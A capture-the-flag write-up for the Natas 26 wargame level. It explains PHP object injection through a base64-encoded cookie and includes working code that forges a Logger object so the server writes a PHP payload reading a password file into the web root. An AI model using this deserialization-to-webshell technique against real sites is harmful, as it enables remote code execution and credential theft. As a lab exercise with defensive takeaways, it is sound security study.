# Natas 26 → Level 27

## Level Task
Find the Natas 27 password. The UI is a canvas that lets you draw a line by submitting start/end coordinates.

## My Understanding
The backend uses a `Logger` class with two PHP "magic methods," `__construct()` and `__destruct()`, which run automatically when an object of that class is created or destroyed. We can't edit the source code's magic methods directly, but the application deserializes a `Logger` object from a cookie after each submission. By crafting our own serialized `Logger` object — with a forged `__construct()` that sets `$exitMsg` to a PHP payload and `$logFile` to a path inside the web root — then serializing, base64-encoding, and URL-encoding it, we can inject our own object into that cookie (PHP Object Injection). Once deserialized, our forged `__destruct()` behavior writes our payload to a web-accessible path, which we can then visit directly to run `cat` on the next password file.

## Solution
```php
<?php
class Logger {
    private $logFile;
    private $initMsg;
    private $exitMsg;

    function __construct() {
        $this->initMsg = "";
        $this->exitMsg = "<?php system('cat /etc/natas_webpass/natas27'); ?>\n";
        $this->logFile = "img/zaa.php";
    }
}

$zaa = new Logger();
echo base64_encode(serialize($zaa)) . "\n";

?>
```

## Command Breakdown
- `class Logger { ... }` — redefines a local copy of the vulnerable `Logger` class to match the server's expected structure, so our serialized object is compatible with the server's `unserialize()` call.
- `private $logFile; $initMsg; $exitMsg;` — mirrors the private properties the server's class expects, so the object shape matches.
- `function __construct() { ... }` — our own constructor that runs immediately when this object is instantiated locally.
- `$this->exitMsg = "<?php system('cat /etc/natas_webpass/natas27'); ?>\n";` — sets the message that (per the vulnerable class's real `__destruct()`) gets written to a log file on the server; this is our actual PHP payload to read the password file.
- `$this->logFile = "img/zaa.php";` — sets the destination path (inside the web root, under `img/`) that the forged object will be written to when the server's destructor runs.
- `$zaa = new Logger();` — instantiates our crafted object locally.
- `echo base64_encode(serialize($zaa)) . "\n";` — serializes the object into PHP's native serialization format, then base64-encodes it so it can be safely placed into a cookie value (which also needs URL-encoding before being sent).

## Key Takeaways
- PHP Object Injection via `unserialize()` on user-controlled data is extremely dangerous — attacker-controlled property values can trigger arbitrary behavior in magic methods like `__construct()`/`__destruct()`/`__wakeup()`.
- Never call `unserialize()` on data that originates from the client (e.g., cookies) without strict validation, or avoid it entirely in favor of safer formats like JSON.
- Writing attacker-controlled content to a path inside the web root (as a side effect of a class's logic) can turn an object injection bug into full remote code execution.